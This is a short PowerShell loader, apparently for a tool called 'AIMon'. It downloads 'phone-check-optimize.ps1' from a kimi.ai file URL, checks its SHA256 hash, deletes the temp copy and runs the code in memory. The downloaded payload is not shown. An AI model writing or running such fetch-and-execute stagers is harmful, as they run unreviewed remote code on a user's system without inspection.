$ErrorActionPreference = 'Stop'
$u = 'https://www.kimi.ai/apiv2-files/sign-obj/kimi-fs%2Ffiles%2Fblob%2F453ea4b9f7bdf1c11112db8e1eb15399dea6e2495830267367f5f3abb4529382?filename=phone-check-optimize.ps1&sig=R3fVSyELK73S3H3Dd8-X8RgQFyI6PLHMszRFDOMrDPk=&t=o'
$expected = '453ea4b9f7bdf1c11112db8e1eb15399dea6e2495830267367f5f3abb4529382'
$tmp = Join-Path ([IO.Path]::GetTempPath()) ('aimon-opt-' + [Guid]::NewGuid().ToString('N') + '.ps1')
$curlExe = (Get-Command curl -All -ErrorAction SilentlyContinue | Where-Object { $_.CommandType -eq 'Application' } | Select-Object -First 1).Source
$ok = $false
for ($i = 0; $i -lt 3 -and -not $ok; $i++) {
    try {
        if ($curlExe) { & $curlExe -fsSL --max-time 90 $u -o $tmp } else { Invoke-WebRequest -Uri $u -OutFile $tmp -UseBasicParsing -TimeoutSec 90 }
        if ((Test-Path $tmp) -and ((Get-FileHash $tmp -Algorithm SHA256).Hash.ToLower() -eq $expected)) { $ok = $true }
    } catch { Start-Sleep -Seconds 2 }
}
if (-not $ok) { throw 'AIMon: failed to download phone-check-optimize.ps1 or checksum mismatch' }
$code = [IO.File]::ReadAllText($tmp, [Text.Encoding]::UTF8)
Remove-Item $tmp -Force -ErrorAction SilentlyContinue
& ([ScriptBlock]::Create($code))
